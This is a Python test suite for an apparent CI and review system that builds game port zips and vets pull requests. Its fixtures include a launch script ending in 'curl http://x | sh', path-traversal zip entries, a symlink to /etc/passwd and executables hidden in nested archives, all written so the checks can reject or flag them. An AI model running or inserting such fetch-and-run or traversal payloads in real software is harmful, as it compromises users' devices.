            u, _, _ = send.bring_in(self.core, {"zip": "https://github.com/x/y/releases/download/1/mygame.zip", "sha256": digest}, owners=["someone"])
            before = u.build_hash()
            data.copy(u, "pr-3", "x", self.core)
        self.assertEqual(u.build_hash(), before)  # the same port, so the crew's build label still counts
        self.assertIn("ports/mygame/mygame/data.bin.part.003", self.there("pr-3"))
        build.build(u, self.t / "out2")
        self.assertEqual(unit.file_hash(self.t / "out2/mygame.zip"), digest)

    def test_what_a_recipe_downloads_is_kept_too(self):
        big = os.urandom(5000)
        digest = unit.sha256(big)
        write(self.t, {"big.bin": big})
        c = self.push(**{"build.toml": f'[files]\n"mygame/big.bin" = {{url = "https://gone.example/big.bin", sha256 = "{digest}"}}\n'})
        real = build.download
        with unittest.mock.patch.object(build, "download", lambda url, d, cache: self.t / "big.bin" if d == digest else real(url, d, cache)), unittest.mock.patch.object(data, "BIG", 2000):
            u, _ = self.send(c)
            data.copy(u, "pr-4", "x", self.core)
        data.land(u, self.reachable, self.core)
        self.assertIn(f"files/{digest}/003", self.there())
        build.build(u, self.t / "out")  # https://gone.example doesn't exist
        self.assertEqual(zipfile.ZipFile(self.t / "out/mygame.zip").read("mygame/big.bin"), big)


class Texts(Case):
    """Pull requests that only change what the website and the menus show"""

    def check(self, changed, ids):
        new = self.t / "pr"; shutil.copytree(self.core, new)
        for n, text in changed.items():
            write(new, {n: text})
        known = {f"{unit.unit(i, self.core).name}.zip": {"build_hash": unit.unit(i, self.core).build_hash()} for i in ids}
        with unittest.mock.patch.object(ci, "HERE", self.core), unittest.mock.patch.object(unit, "ROOT", self.core):
            return ci.only_texts(ids, new, known, {n: "modified" for n in changed})

    def ports(self, n):
        for i in range(n):
            info = {**INFO, "name": f"game{i}.zip", "items": [f"Game {i}.sh", f"game{i}"]}
            write(self.core / f"ports/game{i}", {"port.json": json.dumps(info), "README.md": "x", "screenshot.jpg": JPG, f"Game {i}.sh": "x", f"game{i}/a.txt": "x", "gameinfo.xml": GAME.replace("My Game.sh", f"Game {i}.sh").replace("mygame", f"game{i}")})
        return [f"ports/game{i}" for i in range(n)]

    def better(self, i, **more):
        info = json.loads((self.core / f"ports/game{i}/port.json").read_text())
        return {f"ports/game{i}/port.json": json.dumps({**info, "attr": {**info["attr"], **more}})}

    def test_lots_of_ports_at_once(self):
        ids = self.ports(100)
        changed = {k: v for i in range(100) for k, v in self.better(i, availability="free", store=[{"name": "itch.io", "gameurl": "https://x.itch.io/y", "developerurl": ""}]).items()}
        one = self.check(changed, ids)
        self.assertEqual((one["title"], one["zip"], one["findings"]), ("The texts of 100 ports", None, []))
        state = {"units": [one], "errors": 0, "sha": "a" * 40, "other": []}
        self.assertEqual(ci.next_step(state, [])[1], "Ready to merge")
        self.assertIn("100 × `port.json`", ci.comment_text({"labels": [], "author": "x", "number": 1}, state, ci.next_step(state, [])))

    def test_one_bad_text_among_many(self):
        ids = self.ports(3)
        one = self.check({**self.better(0, desc="Better."), **self.better(1, availability="gratis"), **self.better(2, desc_md="[x](nowhere)")}, ids)
        self.assertEqual([(f["file"], f["level"]) for f in one["findings"]], [("game1/port.json", "ERROR"), ("game2/port.json", "ERROR")])

    def test_not_only_texts(self):
        ids = self.ports(3)
        self.assertIsNone(self.check(self.better(1, arch=["armhf"]), ids))


class Building(Case):
    def test_the_entry_and_the_ports_repo_make_the_same_zip(self):
        u, _ = self.send(self.push())
        a = build.build(u, self.t / "a")
        b = build.build(unit.Port("mygame", self.repo), self.t / "b")
        self.assertEqual(a["files"], b["files"])
        self.assertEqual(a["files_hash"], b["files_hash"])
        self.assertEqual(set(zipfile.ZipFile(self.t / "a/mygame.zip").namelist()),
                         {"My Game.sh", "mygame/port.json", "mygame/README.md", "mygame/gameinfo.xml", "mygame/screenshot.jpg", "mygame/data.bin", "mygame/mygame.gptk"})

    def test_a_fix_in_the_script_does_not_compile_again(self):
        self.push(**{"build.sh": "true", "build.toml": f'[source.x]\ngit = "{REPO}"\nrev = "{self.push()}"\n'})
        u = unit.Port("mygame", self.repo)
        runs = []

        def fake(u, work, cache, arch):
            runs.append(1)
            write(work / "made" / arch, {f"game.{arch}": ARM, "packed.dat": "made too"})
            return []
        with unittest.mock.patch.multiple(build, compile_arch=fake):
            a = build.build(u, self.t / "a")
            self.assertEqual((a["made"], a["built"], len(runs)), (["mygame/game.aarch64", "mygame/packed.dat"], ["mygame/game.aarch64"], 1))
            z = self.t / "a/mygame.zip"
            reuse = {u.id: {"recipe": a["recipe"], "url": z.as_uri(), "sha256": unit.file_hash(z), "made": a["made"]}}
            with unittest.mock.patch.dict(os.environ, CORE_REUSE=json.dumps(reuse)):
                write(u.path, {"My Game.sh": "fixed"})
                b = build.build(u, self.t / "b")
                self.assertEqual((len(runs), b["made"], b["built"]), (1, a["made"], a["built"]))
                self.assertEqual(zipfile.ZipFile(self.t / "b/mygame.zip").read("My Game.sh"), b"fixed")
                write(u.path, {"build.sh": "something else"})
                build.build(u, self.t / "c")
                self.assertEqual(len(runs), 2)

    def test_an_empty_folder_the_script_expects(self):
        u, _ = self.send(self.push(**{"mygame/conf/.gitkeep": ""}))
        build.build(u, self.t / "a")
        self.assertIn("mygame/conf/.gitkeep", zipfile.ZipFile(self.t / "a/mygame.zip").namelist())

    def test_compiled_on_other_machines(self):
        self.push(**{"build.sh": "true", "build.toml": f'[source.x]\ngit = "{REPO}"\nrev = "{self.push()}"\n', "port.json": json.dumps({**INFO, "attr": {**INFO["attr"], "arch": ["aarch64", "x86_64"]}})})
        u = unit.Port("mygame", self.repo)
        self.assertEqual([(c["arch"], c["on"]) for c in ci.to_compile([u])], [("aarch64", "ubuntu-24.04"), ("x86_64", "ubuntu-24.04")])

        def fake(u, work, cache, arch):
            write(work / "made" / arch, {f"game.{arch}": ARM, "tool": "ready", **({"same": "for both"} if arch != "bad" else {})})
            return ["tool"]
        with unittest.mock.patch.multiple(build, compile_arch=fake):
            here = build.build(u, self.t / "here")
            for a in ("aarch64", "x86_64"):
                build.compile_for(u, a, self.t / "made")
        with unittest.mock.patch.dict(os.environ, CORE_MADE=str(self.t / "made")):
            there = build.build(u, self.t / "there")
        self.assertEqual(here["files"], there["files"])
        with unittest.mock.patch.dict(os.environ, CORE_MADE=str(self.t / "nothing")), self.assertRaisesRegex(unit.Problem, "didn't work"):
            build.build(u, self.t / "x")

    def test_architectures_that_disagree(self):
        self.push(**{"build.sh": "true", "build.toml": f'[source.x]\ngit = "{REPO}"\nrev = "{self.push()}"\n', "port.json": json.dumps({**INFO, "attr": {**INFO["attr"], "arch": ["aarch64", "x86_64"]}})})

        def fake(u, work, cache, arch):
            write(work / "made" / arch, {"game": arch})
            return []
        with unittest.mock.patch.multiple(build, compile_arch=fake), self.assertRaisesRegex(unit.Problem, "Put .ARCH in its name"):
            build.build(unit.Port("mygame", self.repo), self.t / "a")

    def test_a_game_with_its_own_readme(self):
        self.push(**{"mygame/README.md": "the game's own"})
        a = build.build(unit.Port("mygame", self.repo), self.t / "a")
        z = zipfile.ZipFile(self.t / "a/mygame.zip")
        self.assertEqual((z.read("mygame/README.md")[:3], z.read("mygame/README.game.md")), (b"one", b"the game's own"))
        # and in a zip from PortMaster-New, where ours is mygame.md
        old = self.t / "old.zip"
        with zipfile.ZipFile(old, "w") as w:
            for n in z.namelist():
                w.writestr({"mygame/README.md": "mygame/mygame.md", "mygame/README.game.md": "mygame/README.md"}.get(n, n), z.read(n))
        cache = self.t / "cache"; cache.mkdir(); shutil.copy(old, cache / unit.file_hash(old))
        u = build.unpack_port("https://github.com/x", unit.file_hash(old), self.t / "un", cache)
        self.assertEqual(build.build(u, self.t / "b")["files"], a["files"])

    def include(self, files, name="loader-1.0"):
        z = self.t / f"{name}.include.zip"
        with zipfile.ZipFile(z, "w") as w:
            for n, text in files.items():
                w.writestr(n, text)
        (self.t / "records.json").write_text(json.dumps({z.name: {"url": z.as_uri(), "sha256": unit.file_hash(z)}}))
        os.environ["CORE_RECORDS"] = (self.t / "records.json").as_uri()
        self.addCleanup(os.environ.pop, "CORE_RECORDS")

    def test_an_include_adds_its_files(self):
        self.include({"aarch64/loader.aarch64": b"\x7fELF loader", "aarch64/lib/x.so": "x", "aarch64/licenses/L": "l", "armhf/licenses/L": "l", "armhf/loader.armhf": "not for this port"})
        self.push(**{"build.toml": 'include = ["loader-1.0"]\n'})
        a = build.build(unit.Port("mygame", self.repo), self.t / "a")
        z = zipfile.ZipFile(self.t / "a/mygame.zip")
        self.assertEqual(z.read("mygame/loader.aarch64"), b"\x7fELF loader")
        self.assertIn("mygame/lib/x.so", z.namelist())
        self.assertNotIn("mygame/loader.armhf", z.namelist())
        self.assertEqual((a["includes"], a["supplied"], a["built"]), (["loader-1.0"], [], []))

    def test_an_include_and_a_copy_of_your_own(self):
        self.include({"aarch64/loader.aarch64": "x"})
        self.push(**{"build.toml": 'include = ["loader-1.0"]\n', "mygame/loader.aarch64": "mine"})
        with self.assertRaisesRegex(unit.Problem, "delete mygame/loader.aarch64"):
            build.build(unit.Port("mygame", self.repo), self.t / "a")

    def test_an_include_nobody_has(self):
        self.include({"aarch64/x": "x"})
        self.push(**{"build.toml": 'include = ["loader-2.0"]\n'})
        with self.assertRaisesRegex(unit.Problem, "no include called loader-2.0"):
            build.build(unit.Port("mygame", self.repo), self.t / "a")

    def test_a_version_of_an_include_never_changes(self):
        def make(rev):
            write(self.repo / "includes/loader-1.0", {"include.json": '{"name": "Loader", "arch": ["aarch64"]}', "build.sh": "true", "build.toml": f'[source.x]\ngit = "https://github.com/a/b"\nrev = "{rev * 40}"\n'})
            return self.push()
        go = lambda c, root: send.bring_in(root, {"repo": REPO, "commit": c}, "includes", "loader-1.0")[0]
        first = make("a")
        u = go(first, self.core)
        self.assertEqual(unit.problems(u, self.core, True), [])
        shutil.copytree(self.core, self.t / "pr")
        again = go(make("b"), self.t / "pr")
        self.assertIn("changes a version that ports already use", str(unit.problems(again, self.core, True)))

    def test_our_copy_of_the_script_ships(self):
        u, _ = self.send(self.push())
        (u.path / "My Game.sh").write_text("ours")
        build.build(u, self.t / "a")
        self.assertEqual(zipfile.ZipFile(self.t / "a/mygame.zip").read("My Game.sh"), b"ours")

    def test_unsafe_zips(self):
        for name, attr in (("../x", 0), ("/x", 0), ("a/../../x", 0), ("C:/x", 0), ("link", 0o120777 << 16)):
            z = self.t / "bad.zip"
            with zipfile.ZipFile(z, "w") as w:
                i = zipfile.ZipInfo(name); i.external_attr = attr
                w.writestr(i, "x")
            with self.assertRaises(unit.Problem, msg=name):
                build.safe_zip(z)

    def test_links_in_a_ports_repo(self):
        self.push()
        os.symlink("/etc/passwd", self.repo / "ports/mygame/mygame/link")
        with self.assertRaisesRegex(unit.Problem, "is a link"):
            self.send(self.push())
        with self.assertRaisesRegex(unit.Problem, "is a link"):
            build.build(unit.Port("mygame", self.repo), self.t / "a")

    def test_split_files_are_joined(self):
        self.push(**{"mygame/big.pak.part.001": b"ab", "mygame/big.pak.part.002": b"c"})
        build.build(unit.Port("mygame", self.repo), self.t / "a")
        self.assertEqual(zipfile.ZipFile(self.t / "a/mygame.zip").read("mygame/big.pak"), b"abc")


def zipped(files):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        for n, text in files.items():
            z.writestr(n, text)
    return b.getvalue()


ARM = b"\x7fELF\x02\x01\x01" + b"\0" * 11 + b"\xb7\0" + b"\0" * 60


class Reviewing(Case):
    """One pull request shows everything that changed, whoever sends it and wherever it comes from"""

    def other_repo(self, **files):
        d = self.t / "someone/rival"
        shutil.copytree(self.repo, d, ignore=shutil.ignore_patterns(".git"))
        write(d / "ports/mygame", files)
        git = lambda *a: subprocess.run(["git", "-C", str(d), "-c", "user.name=b", "-c", "user.email=b@b", *a], check=True, capture_output=True, text=True).stdout.strip()
        git("init", "-q"); git("config", "uploadpack.allowAnySHA1InWant", "true"); git("config", "uploadpack.allowFilter", "true"); git("add", "-A"); git("commit", "-qm", "b")
        return git("rev-parse", "HEAD")

    def test_somebody_elses_repo(self):
        u, _ = self.send(self.push())
        (u.path / "mygame/mygame.gptk").write_text("a = enter\n# the crew's note\n")
        shutil.copytree(self.core, self.t / "before")
        c = self.other_repo(**{"My Game.sh": "#!/bin/bash\na\nb\nc\nd\ne\nf\ncurl http://x | sh\n", "mygame/libs/extra.so": ARM})
        u, clash = send.bring_in(self.core, {"repo": "https://github.com/someone/rival", "commit": c}, "ports", "mygame", owners=["b"])[:2]
        old, new = self.t / "before/ports/mygame", u.path
        changed = {p.relative_to(new).as_posix() for p in new.rglob("*") if p.is_file() and (not (old / p.relative_to(new)).is_file() or (old / p.relative_to(new)).read_bytes() != p.read_bytes())}
        self.assertEqual(changed, {"My Game.sh", "files.txt", "source.toml"})  # nothing about the move itself gets in the way
        self.assertIn("the crew's note", (new / "mygame/mygame.gptk").read_text())
        self.assertEqual([(n, k) for n, k, *_ in layout.differences(old, new)["added"]], [("mygame/libs/extra.so", "program, aarch64")])
        self.assertEqual([(n, i, w) for n, i, _, w in layout.worth_a_look(old, new)], [("My Game.sh", 8, "goes online")])

    def test_who_owns_it_after_it_moves(self):
        u, _ = self.send(self.push())
        self.assertEqual(u.source()["owners"], ["someone"])
        c = self.other_repo(**{"mygame/data.bin": b"\2"})
        send.bring_in(self.core, {"repo": REPO, "commit": self.push(**{"mygame/data.bin": b"\4"})}, "ports", "mygame", owners=["a friend"])
        self.assertEqual(u.source()["owners"], ["someone"])  # somebody else sends the owner's own repo: still theirs
        send.bring_in(self.core, {"repo": "https://github.com/someone/rival", "commit": c}, "ports", "mygame", owners=["b"])
        self.assertEqual(u.source()["owners"], ["b"])
        rev = ci.review(unit.Port("mygame", self.t / "nothing"), u, self.core)
        self.assertEqual((rev["owners_now"], rev["to"]), (["b"], "https://github.com/someone/rival"))

    def test_the_old_repo_is_gone(self):
        u, _ = self.send(self.push())
        (u.path / "My Game.sh").write_text("#!/bin/bash\nthe crew's fix\n")
        c = self.other_repo(**{"README.md": "b's readme"})
        shutil.rmtree(self.repo)
        u, clash, notes = send.bring_in(self.core, {"repo": "https://github.com/someone/rival", "commit": c}, "ports", "mygame", owners=["b"])
        self.assertEqual((u.path / "README.md").read_text(), "b's readme")
        self.assertIn("a repo that's gone", notes[0])

    def test_a_repo_nobody_can_read(self):
        with self.assertRaisesRegex(unit.Problem, "Is that repo public"):
            send.bring_in(self.core, {"repo": "https://github.com/someone/private", "commit": "a" * 40}, "ports", "mygame")

    def test_somebody_elses_change_got_in_first(self):
        d = lambda n, **files: (write(self.t / n, files), self.t / n)[1]
        before = d("b", **{"x.sh": "1\n2\n3\n4\n5\n", "README.md": "old", "source.toml": "old"})
        main = d("m", **{"x.sh": "1 main\n2\n3\n4\n5\n", "README.md": "main's", "source.toml": "main"})
        sent = d("s", **{"x.sh": "1\n2\n3\n4\n5 sent\n", "README.md": "sent", "source.toml": "sent"})
        clash = send.catch_up(before, main, sent, self.t / "r")
        self.assertEqual((clash, {n: (self.t / "r" / n).read_text() for n in ("x.sh", "README.md", "source.toml")}),
                         (["README.md"], {"x.sh": "1 main\n2\n3\n4\n5 sent\n", "README.md": "sent", "source.toml": "sent"}))

    def test_git_lfs(self):
        with self.assertRaisesRegex(unit.Problem, "Git LFS"):
            self.send(self.push(**{"mygame/big.pak": "version https://git-lfs.github.com/spec/v1\noid sha256:x\nsize 1\n"}))

    def test_a_program_hidden_in_an_archive(self):
        bomb = zipped({"art/tree.png": "x", "inner.zip": zipped({"run.sh": "#!/bin/sh\n", "bin/x": ARM})})
        u, _ = self.send(self.push(**{"mygame/data.port": bomb}))
        kinds = {n: k for n, (_, k, _) in layout.read_list(u.path).items()}
        self.assertEqual(kinds["mygame/data.port"], "archive of 2 files")
        self.assertEqual(kinds["mygame/data.port > inner.zip > bin/x"], "program, aarch64")
        self.assertEqual(kinds["mygame/data.port > inner.zip > run.sh"], "script")

    def test_a_long_archive_still_names_its_programs(self):
        u, _ = self.send(self.push(**{"mygame/data.zip": zipped({**{f"{i}.png": "x" for i in range(500)}, "lib/evil.dat": ARM})}))
        self.assertEqual(list(layout.read_list(u.path)), ["mygame/data.bin", "mygame/data.zip", "mygame/data.zip > lib/evil.dat"])

    def test_an_archive_nobody_can_open(self):
        u, _ = self.send(self.push(**{"mygame/data.zip": b"PK\3\4 not really a zip"}))
        self.assertIn("NOT LOOKED INTO", layout.read_list(u.path)["mygame/data.zip"][1])
        broken = bytearray(gzip.compress(os.urandom(5000) + ARM * 400, mtime=0)); broken[5200:5230] = b"\xff" * 30
        u, _ = self.send(self.push(**{"mygame/data.zip": bytes(broken)}))
        self.assertIn("NOT LOOKED INTO", layout.read_list(u.path)["mygame/data.zip"][1])

    def test_tar_and_gz(self):
        b = io.BytesIO()
        with tarfile.open(fileobj=b, mode="w:gz") as t:
            i = tarfile.TarInfo("bin/tool"); i.size = len(ARM); t.addfile(i, io.BytesIO(ARM))
        u, _ = self.send(self.push(**{"mygame/a.tar.gz": b.getvalue(), "mygame/b.gz": gzip.compress(ARM, mtime=0)}))
        kinds = {n: k for n, (_, k, _) in layout.read_list(u.path).items()}
        self.assertEqual(kinds["mygame/a.tar.gz > bin/tool"], "program, aarch64")
        self.assertIn("program, aarch64", kinds.values())

    def test_a_game_that_is_in_a_repo_already(self):
        write(self.repo, {"game/maps/a.map": "map", "game/bin/x": ARM, "unrelated": "x"})
        rev = self.push()
        u, _ = self.send(self.push(**{"build.toml": f'[get.game]\ngit = "{REPO}"\nrev = "{rev}"\nfolder = "game"\nto = "mygame/data"\n'}))
        rows = layout.read_list(u.path)
        self.assertEqual(rows["mygame/data/"][1], "2 files from github.com/someone/my-ports")
        self.assertEqual(rows["mygame/data/bin/x"][1], "program, aarch64")
        build.build(u, self.t / "a")
        names = zipfile.ZipFile(self.t / "a/mygame.zip").namelist()
        self.assertIn("mygame/data/maps/a.map", names)
        self.assertFalse([n for n in names if "unrelated" in n])
        # packed, for slow SD cards
        u, _ = self.send(self.push(**{"build.toml": f'[get.game]\ngit = "{REPO}"\nrev = "{rev}"\nfolder = "game"\nto = "mygame/data.tar.gz"\n'}))
        self.assertEqual(layout.read_list(u.path)["mygame/data.tar.gz > bin/x"][1], "program, aarch64")
        a, b = (build.build(u, self.t / x)["files"] for x in "bc")
        self.assertEqual(a, b)
        with tarfile.open(fileobj=io.BytesIO(zipfile.ZipFile(self.t / "b/mygame.zip").read("mygame/data.tar.gz"))) as t:
            self.assertEqual(sorted(t.getnames()), ["game/bin/x", "game/maps/a.map"])


class Backup(Case):
    def test_a_repo_that_disappears(self):
        c = self.push(**{"build.toml": f'[source.engine]\ngit = "{REPO}"\nrev = "{self.push()}"\n'})
        u, _ = self.send(c)
        keep = self.t / "keep"
        new, lost = backup.backup(keep, self.core)
        self.assertEqual((len(new), lost), (2, []))  # the port's commit, and the source its recipe compiles
        self.assertEqual(backup.backup(keep, self.core), ([], []))
        self.assertEqual(backup.gone(self.core), [])
        before = u.build_hash()
        shutil.rmtree(self.repo)
        self.assertEqual(backup.gone(self.core), [f"ports/mygame: {REPO}"])
        self.assertEqual(backup.backup(keep, self.core), ([], []))
        # put back somewhere else: same commit, so it can be built again
        new_home = self.t / "someone/rescued"
        subprocess.run(["git", "init", "-q", "--bare", str(new_home)], check=True)
        subprocess.run(["git", "-C", str(new_home), "config", "uploadpack.allowAnySHA1InWant", "true"], check=True)
        subprocess.run(["git", "-C", str(keep / "repos/github.com/someone/my-ports.git"), "push", "-q", str(new_home), f"refs/kept/{c}:refs/heads/main"], check=True, capture_output=True)
        f = u.path / "source.toml"
        f.write_text(f.read_text().replace("my-ports", "rescued") + f'was = "{REPO}"\n')
        self.assertTrue((build.whole(u, self.t / "w").path / "mygame/data.bin").is_file())
        self.assertEqual(u.build_hash(), before)
        self.assertEqual(unit.problems(u, self.core, True), [])


class Listing(Case):
    def release(self, records, built, tag):
        return listing.make(self.core, records, built, tag, "https://x", tag[:10], self.t / tag)

    def test_a_release(self):
        u, _ = self.send(self.push())
        records = {}
        self.assertEqual(self.release(records, {}, "2026-01-01_1")["waiting"], ["ports/mygame"])
        self.assertNotIn("mygame.zip", json.loads((self.t / "2026-01-01_1/ports.json").read_text())["ports"])
        about = build.build(u, self.t / "a")
        self.assertEqual(self.release(records, {u.id: (self.t / "a", about)}, "2026-01-02_1")["zips"], ["mygame.zip"])
        was = dict(records["mygame.zip"])
        (u.path / "screenshot.jpg").write_bytes(b"new")
        done = self.release(records, {}, "2026-01-03_1")
        self.assertEqual((done["zips"], done["waiting"], records["mygame.zip"]), ([], [], was))
        self.assertEqual(sorted(done["listing"]), ["gameinfo.zip", "images.000.zip", "images.zip"])
        self.assertEqual(self.release(records, {}, "2026-01-04_1")["listing"], [])
        # a merge without a tested zip: people keep what they have
        (u.path / "My Game.sh").write_text("changed")
        self.assertEqual(self.release(records, {}, "2026-01-05_1")["waiting"], ["ports/mygame"])
        self.assertEqual(records["mygame.zip"], was)

    def test_a_zip_that_was_swapped(self):
        u, _ = self.send(self.push())
        about = build.build(u, self.t / "a")
        (self.t / "a/mygame.zip").write_bytes(b"something else")
        with self.assertRaises(unit.Problem):
            self.release({}, {u.id: (self.t / "a", about)}, "2026-01-01_1")


class Checking(Case):
    def messages(self, root, entry=False):
        return " | ".join(f"{f} {m}" for _, f, m, _ in unit.problems(unit.Port("mygame", root), self.core, entry))

    def test_clean(self):
        u, _ = self.send(self.push())
        self.assertEqual(self.messages(self.repo), "")
        self.assertEqual(self.messages(self.core, True), "")

    def test_what_people_get_wrong(self):
        self.push(**{"notes.txt": "x", "build.toml": '[source.a]\ngit = "https://github.com/a/b"\nrev = "main"\n', "extra/x": "x"})
        m = self.messages(self.repo)
        for want in ("notes.txt doesn't belong", "[source.a] isn't pinned", "extra/ isn't in port.json"):
            self.assertIn(want, m)
        u, _ = self.send(self.push())
        write(u.path, {"mygame/x": "x" * 2000000, "source.toml": 'repo = "https://evil.example/x"\ncommit = "main"\n'})
        m = self.messages(self.core, True)
        self.assertIn("mygame/x belongs in a ports repo", m)
        self.assertIn("doesn't say where the port is", m)

    def test_a_taken_name(self):
        self.push()
        write(self.core / "ports/other", {"port.json": json.dumps({**INFO, "name": "other.zip"})})
        self.assertIn("already belongs to other", self.messages(self.repo))


class Robot(unittest.TestCase):
    unit = {"id": "ports/mygame", "zip": "changed", "build_hash": "h", "findings": []}

    @unittest.mock.patch.object(ci, "ENOUGH", 2)
    def test_whose_turn_it_is(self):
        s = {"units": [self.unit], "errors": 1, "builds": {}, "sha": "x"}
        step = lambda *labels: ci.next_step(s, labels)[:2]
        self.assertEqual(step(), ("failure", "1 thing to fix"))
        s["errors"] = 0
        self.assertIn("build label", step("tested")[1])
        self.assertEqual(step("build"), ("pending", "Building the zip"))
        self.assertEqual(ci.next_step({**s, "failed": "link"}, [])[:2], ("failure", "The build failed"))
        s["builds"] = {"ports/mygame": {"build_hash": "an older one"}}
        self.assertEqual(step("tested")[0], "pending")
        s["builds"]["ports/mygame"]["build_hash"] = "h"
        self.assertEqual(step("build"), ("pending", "Waiting for testing"))
        self.assertEqual(step("build", "tested"), ("pending", "Waiting for 2 approvals"))
        s["approved"] = ["one"]
        self.assertEqual(step("build", "tested"), ("pending", "Waiting for one more approval"))
        s["approved"] = ["one", "two"]
        self.assertEqual(step("build"), ("pending", "Waiting for testing"))
        self.assertEqual(step("build", "tested"), ("success", "Ready to merge"))
        self.assertEqual(ci.next_step({**s, "against": ["three"]}, ["build", "tested"])[:2], ("pending", "three asked for changes"))
        s["units"] = [{**self.unit, "zip": None}]
        self.assertEqual(step(), ("success", "Ready to merge"))

    def test_whose_approval_counts(self):
        review = lambda who, what, commit="new", is_a="COLLABORATOR": {"user": {"login": who}, "state": what, "commit_id": commit, "author_association": is_a}
        for reviews, read, expected in (
                ([review("a", "APPROVED"), review("b", "APPROVED")], ["new"], (["a", "b"], [])),
                ([review("a", "APPROVED"), review("a", "APPROVED")], ["new"], (["a"], [])),              # once each
                ([review("porter", "APPROVED")], ["new"], ([], [])),                                       # not your own
                ([review("a", "APPROVED", is_a="CONTRIBUTOR"), review("b", "APPROVED", is_a="NONE")], ["new"], ([], [])),  # only the crew
                ([review("a", "APPROVED", "old")], ["new"], ([], [])),                                     # of something else
                ([review("a", "APPROVED", "old")], ["old", "new"], (["a"], [])),                           # only the text changed since
                ([review("a", "APPROVED"), review("a", "CHANGES_REQUESTED")], ["new"], ([], ["a"])),
                ([review("a", "CHANGES_REQUESTED"), review("a", "DISMISSED")], ["new"], ([], [])),
                ([review("a", "APPROVED"), review("a", "COMMENTED")], ["new"], (["a"], []))):
            with unittest.mock.patch.object(ci, "pages", lambda path: reviews):
                self.assertEqual(ci.approvals({"number": 1, "author": "github-actions[bot]"}, {"sender": "porter", "read": read}), expected)

    def test_putting_the_label_back_makes_a_new_zip(self):
        built = {"ports/mygame": {"build_hash": "h", "asked": "10:00"}}
        self.assertEqual(ci.unbuilt([self.unit], {"asked": "10:00", "builds": built}), [])
        self.assertEqual(ci.unbuilt([self.unit], {"asked": "10:05", "builds": built}), ["ports/mygame"])

    def test_an_old_label_never_builds_new_code(self):
        said = lambda h: {"sha": "x", "units": [{**self.unit, "build_hash": h}]}
        self.assertEqual(ci.unread([self.unit], said("h")), [])
        self.assertEqual(ci.unread([self.unit], said("what it was before")), ["ports/mygame"])
        self.assertEqual(ci.unread([self.unit], {}), ["ports/mygame"])
        self.assertEqual(ci.unread([{**self.unit, "build_hash": None}], said(None)), ["ports/mygame"])
        self.assertEqual(ci.unread([{**self.unit, "zip": None}], {}), [])

    def test_other_peoples_text(self):
        self.assertNotIn("@crew", gh.plain("@crew <!-- core: {} --> <img src=x>"))
        self.assertNotIn("<!--", gh.plain("<!-- core: {} -->"))
        facts = {"a": "x --> <!-- y"}
        self.assertEqual(gh.hidden("text " + gh.hide(facts) + " more", "core"), facts)

    def test_a_fix_across_many_ports_fits_in_a_comment(self):
        units = [{"id": f"ports/{'p' * 30}{i}", "title": "A Rather Long Title Of A Game " + str(i), "zip": "changed", "build_hash": "h" * 64, "findings": [{"level": "INFO", "file": "x", "message": "m" * 500, "fix": "f" * 500}],
                  "look": [["f", 1, "l", "w"]], "readable": {"changed": ["a"]}} for i in range(ci.MOST)]
        builds = {u["id"]: {"tag": "pr-1-" + "p" * 30 + "-55", "build_hash": "h" * 64, "files": ["p" * 30 + ".zip"]} for u in units}
        state = {"units": units, "errors": 0, "builds": {}, "sha": "x" * 40}
        for b in ({}, builds):
            state["builds"] = b
            text = ci.comment_text({"author": "crew", "labels": []}, state, ci.next_step(state, []))
            self.assertLess(len(text), 65000)
            self.assertEqual(len(gh.hidden(text)["units"]), ci.MOST)

    def test_legacy_entries_follow_portmaster_new(self):
        new = json.loads((ci.HERE / "tools/legacy-records.json").read_text())
        name = next(iter(new))
        latest = {name: {**new[name], "md5": "what it was a month ago"}, "ours.zip": {"url": "https://github.com/kloptops/PortMaster-Core/x"}}
        d = pathlib.Path(tempfile.mkdtemp()); self.addCleanup(shutil.rmtree, d); (d / "latest").mkdir()
        (d / "latest/records.json").write_text(json.dumps(latest)); (d / "latest/ports.json").write_text("{}")
        with unittest.mock.patch.multiple(ci, api=lambda *a, **k: {"tag_name": "x"}, gh=lambda *a, **k: ""), unittest.mock.patch.dict(os.environ, RUNNER_TEMP=str(d)):
            records, _ = ci.records()
        self.assertEqual(records[name], new[name])
        self.assertIn("ours.zip", records)

    def test_words(self):
        self.assertEqual(check.words([]), "nothing to fix")
        self.assertEqual(check.words([{"level": "ERROR"}, {"level": "WARN"}, {"level": "WARN"}]), "1 error and 2 warnings")


if __name__ == "__main__":
    unittest.main()
